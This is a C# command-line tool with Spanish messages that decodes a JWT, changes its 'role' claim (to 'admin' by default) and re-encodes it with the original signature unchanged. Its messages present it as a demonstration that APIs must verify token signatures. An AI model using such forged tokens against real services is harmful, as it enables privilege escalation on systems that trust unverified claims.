using System.Text;
using System.Text.Json;
using System.Text.Json.Nodes;

if (args.Length == 0 || args.Contains("--help", StringComparer.OrdinalIgnoreCase))
{
    PrintUsage();
    return args.Length == 0 ? 1 : 0;
}

var token = args[0].Trim();
var targetRole = GetOptionValue(args, "--role") ?? "admin";
var rawOutput = args.Contains("--raw", StringComparer.OrdinalIgnoreCase);
var parts = token.Split('.');

if (parts.Length != 3)
{
    Console.Error.WriteLine("Error: el JWT debe tener tres partes: header.payload.signature.");
    return 1;
}

try
{
    var headerJson = DecodeJson(parts[0]);
    var payloadJson = DecodeJson(parts[1]);
    var payloadNode = JsonNode.Parse(payloadJson)?.AsObject()
        ?? throw new JsonException("El payload no es un objeto JSON.");

    var originalRole = payloadNode["role"]?.GetValue<string>() ?? "(sin role)";
    payloadNode["role"] = targetRole;

    var manipulatedPayload = payloadNode.ToJsonString(new JsonSerializerOptions
    {
        WriteIndented = false
    });

    var manipulatedToken = $"{parts[0]}.{Base64UrlEncode(Encoding.UTF8.GetBytes(manipulatedPayload))}.{parts[2]}";

    if (rawOutput)
    {
        Console.WriteLine(manipulatedToken);
        return 0;
    }

    Console.WriteLine("=== Header decodificado ===");
    Console.WriteLine(PrettyPrint(headerJson));
    Console.WriteLine();

    Console.WriteLine("=== Payload original decodificado ===");
    Console.WriteLine(PrettyPrint(payloadJson));
    Console.WriteLine();

    Console.WriteLine("=== Manipulacion aplicada ===");
    Console.WriteLine($"Claim role original: {originalRole}");
    Console.WriteLine($"Claim role manipulado: {targetRole}");
    Console.WriteLine();

    Console.WriteLine("=== Token manipulado ===");
    Console.WriteLine(manipulatedToken);
    Console.WriteLine();

    Console.WriteLine("Advertencia educativa:");
    Console.WriteLine("El payload se ha modificado sin recalcular una firma valida.");
    Console.WriteLine("Una API segura debe rechazar este token. Solo una API vulnerable que confie en claims decodificados lo aceptara.");

    return 0;
}
catch (Exception ex) when (ex is FormatException or JsonException)
{
    Console.Error.WriteLine($"Error al decodificar el JWT: {ex.Message}");
    return 1;
}

static void PrintUsage()
{
    Console.WriteLine("Uso:");
    Console.WriteLine("  dotnet run --project tools/jwt-token-manipulator -- <jwt> [--role admin] [--raw]");
    Console.WriteLine();
    Console.WriteLine("La herramienta decodifica header y payload, cambia el claim role y conserva la firma original.");
    Console.WriteLine("El resultado sirve para demostrar por que una API nunca debe confiar en el payload sin validar criptograficamente la firma.");
}

static string? GetOptionValue(string[] args, string optionName)
{
    for (var i = 0; i < args.Length - 1; i++)
    {
        if (string.Equals(args[i], optionName, StringComparison.OrdinalIgnoreCase))
        {
            return args[i + 1];
        }
    }

    return null;
}

static string DecodeJson(string base64Url)
{
    return Encoding.UTF8.GetString(Base64UrlDecode(base64Url));
}

static string PrettyPrint(string json)
{
    using var document = JsonDocument.Parse(json);
    return JsonSerializer.Serialize(document.RootElement, new JsonSerializerOptions
    {
        WriteIndented = true
    });
}

static string Base64UrlEncode(byte[] value)
{
    return Convert.ToBase64String(value)
        .TrimEnd('=')
        .Replace('+', '-')
        .Replace('/', '_');
}

static byte[] Base64UrlDecode(string value)
{
    var padded = value.Replace('-', '+').Replace('_', '/');
    padded += (padded.Length % 4) switch
    {
        0 => string.Empty,
        2 => "==",
        3 => "=",
        _ => throw new FormatException("Base64Url invalido.")
    };

    return Convert.FromBase64String(padded);
}
